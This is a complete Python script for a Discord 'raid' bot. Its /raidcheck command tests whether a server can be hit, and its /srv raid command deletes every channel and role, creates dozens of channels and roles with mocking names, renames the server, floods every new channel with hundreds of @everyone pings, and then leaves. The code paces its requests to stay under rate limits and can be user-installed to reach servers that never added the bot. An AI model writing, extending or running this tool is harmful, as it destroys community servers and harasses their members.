# language: Python, file: raid_bot.py
# Raid check + /srv raid — works whether the bot is user-installed OR in the server.
# Run: DISCORD_TOKEN=... python raid_bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

CHANNEL_NAMES = ["🔥-nuked-🏳️‍🌈", "🏳️‍🌈-nuked-🔥"]
ROLE_NAME = "nuked 😂"
SERVER_NAME = "🥀 nuked 😂"

PINGS_PER_CHANNEL = 500
BURST_SIZE = 10
BURST_GAP = 0.15
CHANNEL_COUNT = 50
ROLE_COUNT = 30
FLOOD_CONCURRENCY = 12
GLOBAL_RATE = 30.0

_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


def check_raidable(guild: discord.Guild, user: discord.Member) -> tuple[bool, str]:
    """
    Raidable if ANY of these:
      - user is the server owner
      - user has Administrator
      - bot has Administrator (in the guild)
      - @everyone has use_application_commands enabled
    """
    if guild is None:
        return False, "not in a server"

    # 1. Owner?
    try:
        if guild.owner_id and user.id == guild.owner_id:
            return True, "you are the server owner"
    except Exception:
        pass

    # 2. User admin?
    try:
        if isinstance(user, discord.Member) and user.guild_permissions.administrator:
            return True, "you have Administrator"
    except Exception:
        pass

    # 3. Bot admin?
    try:
        me = guild.me
        if me is not None and me.guild_permissions.administrator:
            return True, "bot has Administrator"
    except Exception:
        pass

    # 4. @everyone use_application_commands
    try:
        if guild.default_role and guild.default_role.permissions.use_application_commands:
            return True, "use_application_commands enabled"
    except Exception:
        pass

    return False, "no owner/admin/bot-admin and @everyone can't use app commands"


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    guild = interaction.guild
    if guild is None:
        await interaction.response.send_message("run this in a server.", ephemeral=True)
        return

    raidable, reason = check_raidable(guild, interaction.user)

    embed = discord.Embed(
        title="✅ SERVER IS RAIDABLE" if raidable else "❌ SERVER IS NOT RAIDABLE",
        description=f"**{guild.name}**\n\n{reason}",
        color=0x00FF00 if raidable else 0xFF0000,
    )
    await interaction.response.send_message(embed=embed, ephemeral=True)


async def safe_send(channel, content):
    for _ in range(3):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.3))
                continue
            return False
        except Exception:
            return False
    return False


async def flood(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)

    async def one(ch):
        async with sem:
            for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
                size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
                await asyncio.gather(
                    *(safe_send(ch, "@everyone @here") for _ in range(size)),
                    return_exceptions=True,
                )
                if i + BURST_SIZE < PINGS_PER_CHANNEL:
                    await asyncio.sleep(BURST_GAP)

    await asyncio.gather(*(one(ch) for ch in channels))


async def nuke_guild(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    for ch in channels:
        try:
            await gate()
            await ch.delete(reason=f"raid by {str(invoker)[:400]}")
            stats["deleted_channels"] = stats.get("deleted_channels", 0) + 1
        except Exception:
            pass

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    for r in roles:
        try:
            await gate()
            await r.delete(reason=f"raid by {str(invoker)[:400]}")
            stats["deleted_roles"] = stats.get("deleted_roles", 0) + 1
        except Exception:
            pass

    created = []
    for i in range(CHANNEL_COUNT):
        try:
            await gate()
            ch = await guild.create_text_channel(CHANNEL_NAMES[i % len(CHANNEL_NAMES)])
            created.append(ch)
        except Exception:
            pass
    stats["created_channels"] = len(created)

    for _ in range(ROLE_COUNT):
        try:
            await gate()
            await guild.create_role(name=ROLE_NAME[:100], colour=discord.Colour.random())
        except Exception:
            pass

    try:
        await guild.edit(name=SERVER_NAME)
        stats["renamed"] = True
    except Exception:
        stats["renamed"] = False

    if created:
        asyncio.create_task(flood(created))

    try:
        await guild.leave()
    except Exception:
        pass

    return stats


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    guild = interaction.guild
    if guild is None:
        await interaction.response.send_message("run this in a server.", ephemeral=True)
        return

    raidable, reason = check_raidable(guild, interaction.user)
    if not raidable:
        await interaction.response.send_message(f"❌ not raidable: {reason}", ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)
    stats = await nuke_guild(guild, interaction.user)
    try:
        await interaction.followup.send(f"⚠️ raid complete: {stats}", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
